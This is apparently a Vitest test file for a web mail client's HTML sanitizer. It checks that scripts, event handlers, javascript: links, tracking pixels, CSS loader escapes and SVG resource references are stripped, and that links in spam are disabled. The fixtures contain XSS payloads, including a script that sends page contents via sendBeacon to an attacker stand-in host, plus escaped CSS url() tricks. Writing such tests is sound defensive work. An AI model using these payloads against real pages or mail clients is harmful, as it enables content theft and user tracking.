import { describe, expect, test } from "vitest";
import { buildEmailPreviewSrcDoc, RESPONSIVE_EMAIL_IMAGE_CSS, sanitizeEmailHtml } from "./email-html";

describe("sanitizeEmailHtml", () => {
  test("removes executable markup and unsafe URL handlers", () => {
    const result = sanitizeEmailHtml(`
      <script>navigator.sendBeacon('https://attacker.invalid', document.body.innerHTML)</script>
      <img src="/api/proxy/image?url=https%3A%2F%2Fmail.example.invalid%2Fimage.png" onerror="alert(1)" />
      <a href="javascript:alert(1)" onclick="alert(2)">Open</a>
    `);

    expect(result).not.toMatch(/<script|sendBeacon|onerror|onclick|javascript:/i);
    expect(result).toContain("/api/proxy/image");
    expect(result).toContain("Open");
  });

  test("blocks automatic external image loads while retaining local images", () => {
    const result = sanitizeEmailHtml('<img src="https://tracker.invalid/pixel.gif"><img src="/api/emails/7/attachments/3/image">');

    expect(result).not.toMatch(/<img[^>]+\ssrc="https:\/\/tracker\.invalid/i);
    expect(result).toContain('data-blocked-src="https://tracker.invalid/pixel.gif"');
    expect(result).toContain('data-external-image-blocked="true"');
    expect(result).toContain('src="/api/emails/7/attachments/3/image"');
  });

  test("promotes a Coremail _src placeholder so remote placeholders get the blocked treatment", () => {
    const result = sanitizeEmailHtml('<img _src="https://tracker.invalid/pixel.gif">');

    expect(result).toContain('data-blocked-src="https://tracker.invalid/pixel.gif"');
    expect(result).toContain('data-external-image-blocked="true"');
    expect(result).not.toMatch(/<img[^>]+\s_src=/i);
  });

  test("keeps an existing local src and does not promote a secondary _src", () => {
    const result = sanitizeEmailHtml('<img src="/api/emails/7/attachments/3/image" _src="https://tracker.invalid/pixel.gif">');

    // Existing src wins; the _src placeholder stays inert (browsers ignore it,
    // it is not an executable attribute, and the server already rewrote the
    // real source when one exists).
    expect(result).toContain('src="/api/emails/7/attachments/3/image"');
    expect(result).toContain('_src="https://tracker.invalid/pixel.gif"');
  });
});

test("defines responsive sizing for inline email images", () => {
  expect(RESPONSIVE_EMAIL_IMAGE_CSS).toContain("width: auto !important");
  expect(RESPONSIVE_EMAIL_IMAGE_CSS).toContain("height: auto !important");
  expect(RESPONSIVE_EMAIL_IMAGE_CSS).toContain("max-width: 100% !important");
  expect(RESPONSIVE_EMAIL_IMAGE_CSS).toContain("max-height: 80vh");
  expect(RESPONSIVE_EMAIL_IMAGE_CSS).toContain("margin: 12px 0 !important");
});

test("keeps http links only on anchors and removes external passive resource attributes", () => {
  const result = sanitizeEmailHtml(`
    <a href="https://safe.example/path">safe link</a>
    <video poster="https://tracker.invalid/poster.jpg"></video>
    <source src="https://tracker.invalid/video.mp4">
    <input src="https://tracker.invalid/input.png">
    <svg><use href="https://tracker.invalid/symbol.svg"></use><image xlink:href="https://tracker.invalid/image.svg"></image></svg>
    <img src="/api/emails/7/attachments/3/image">
    <img src="https://tracker.invalid/pixel.gif">
  `);

  expect(result).toContain('href="https://safe.example/path"');
  expect(result).toContain('src="/api/emails/7/attachments/3/image"');
  expect(result).not.toContain("https://tracker.invalid/poster.jpg");
  expect(result).not.toContain("https://tracker.invalid/video.mp4");
  expect(result).not.toContain("https://tracker.invalid/input.png");
  expect(result).not.toContain("https://tracker.invalid/symbol.svg");
  expect(result).not.toContain("https://tracker.invalid/image.svg");
});

test("removes legacy passive URLs and CSS loader escapes while retaining plain inline style", () => {
  const result = sanitizeEmailHtml(`
    <table background="https://tracker.invalid/background.png"><tr><td>mail</td></tr></table>
    <blockquote cite="https://tracker.invalid/quote"></blockquote>
    <div data="https://tracker.invalid/data.bin"></div>
    <div style="u\\72l(https://tracker.invalid/escaped.png)"></div>
    <div style="@import url(https://tracker.invalid/import.css)"></div>
    <span style="color: red; font-weight: bold">plain</span>
  `);

  expect(result).not.toContain("https://tracker.invalid/background.png");
  expect(result).not.toContain("https://tracker.invalid/quote");
  expect(result).not.toContain("https://tracker.invalid/data.bin");
  expect(result).not.toContain("https://tracker.invalid/escaped.png");
  expect(result).not.toContain("https://tracker.invalid/import.css");
  expect(result).not.toMatch(/style="[^"]*u\\72l/i);
  expect(result).not.toMatch(/style="[^"]*@import/i);
  expect(result).toContain('style="color: red; font-weight: bold"');
});

test("blocks CSS image-set loaders and SVG presentation resource escapes", () => {
  const result = sanitizeEmailHtml(`
    <div style="background-image:image-set(&quot;https://tracker.invalid/a.png&quot; 1x)">image</div>
    <svg><rect filter="url(https://tracker.invalid/f.svg#x)" fill="url(https://tracker.invalid/p.svg#x)"></rect></svg>
    <span style="color:red">plain</span>
  `);

  expect(result).not.toContain("https://tracker.invalid/a.png");
  expect(result).not.toContain("https://tracker.invalid/f.svg");
  expect(result).not.toContain("https://tracker.invalid/p.svg");
  expect(result).not.toContain("<svg");
  expect(result).toContain('style="color:red"');
});

test("disables links and interactive controls when isSpam is true", () => {
  const result = sanitizeEmailHtml(`
    <div>
      <p>Please visit <a href="https://phishing.example/login">our site</a> to claim your prize.</p>
      <button type="submit">Claim</button>
      <input type="text" name="pin" value="1234">
    </div>
  `, { isSpam: true });

  expect(result).not.toContain("href=");
  expect(result).toContain('data-disabled-link="https://phishing.example/login"');
  expect(result).toContain('tabindex="-1"');
  expect(result).toContain('aria-disabled="true"');
  expect(result).toContain('title="垃圾邮件已禁用正文链接"');
  expect(result).toContain('disabled="true"');
});

describe("buildEmailPreviewSrcDoc", () => {
  test("wraps sanitized HTML in a realistic white-paper preview shell and preserves layout tables", () => {
    expect(buildEmailPreviewSrcDoc("")).toBe("");
    expect(buildEmailPreviewSrcDoc("<script>alert(1)</script>")).toBe("");

    const doc = buildEmailPreviewSrcDoc(
      '<table role="presentation"><tr><td><p>预览段落</p><a href="https://example.test">链接</a><button type="button">按钮</button></td></tr></table>',
      { disableLinks: true },
    );

    expect(doc).toContain("<!DOCTYPE html>");
    expect(doc).toContain("padding: 22px 28px;");
    expect(doc).toContain('table[role="presentation"]');
    expect(doc).toContain("预览段落");
    expect(doc).not.toMatch(/href="https:\/\/example\.test"/);
    expect(doc).toContain('aria-disabled="true"');
    expect(doc).toContain('disabled="true"');
  });
});

test("promotes safe Coremail _href links, strips unsafe _href, and trims trailing spacer nodes", () => {
  const promoted = sanitizeEmailHtml(
    '<p><a _href="https://example.test/doc" style="color:#195E99">文档</a><a _href="javascript:alert(1)">坏链</a></p><p>结尾正文</p><br><br>&nbsp;<div><br></div>',
  );
  expect(promoted).toContain('href="https://example.test/doc"');
  expect(promoted).not.toContain("_href=");
  expect(promoted).not.toContain("javascript:");
  expect(promoted).toMatch(/<p>结尾正文<\/p>$/);

  const spam = sanitizeEmailHtml('<p><a _href="https://phishing.example/x">点我</a></p>', { isSpam: true });
  expect(spam).not.toContain("href=");
  expect(spam).not.toContain("_href=");
  expect(spam).toContain('data-disabled-link="https://phishing.example/x"');
  expect(spam).toContain('aria-disabled="true"');
});

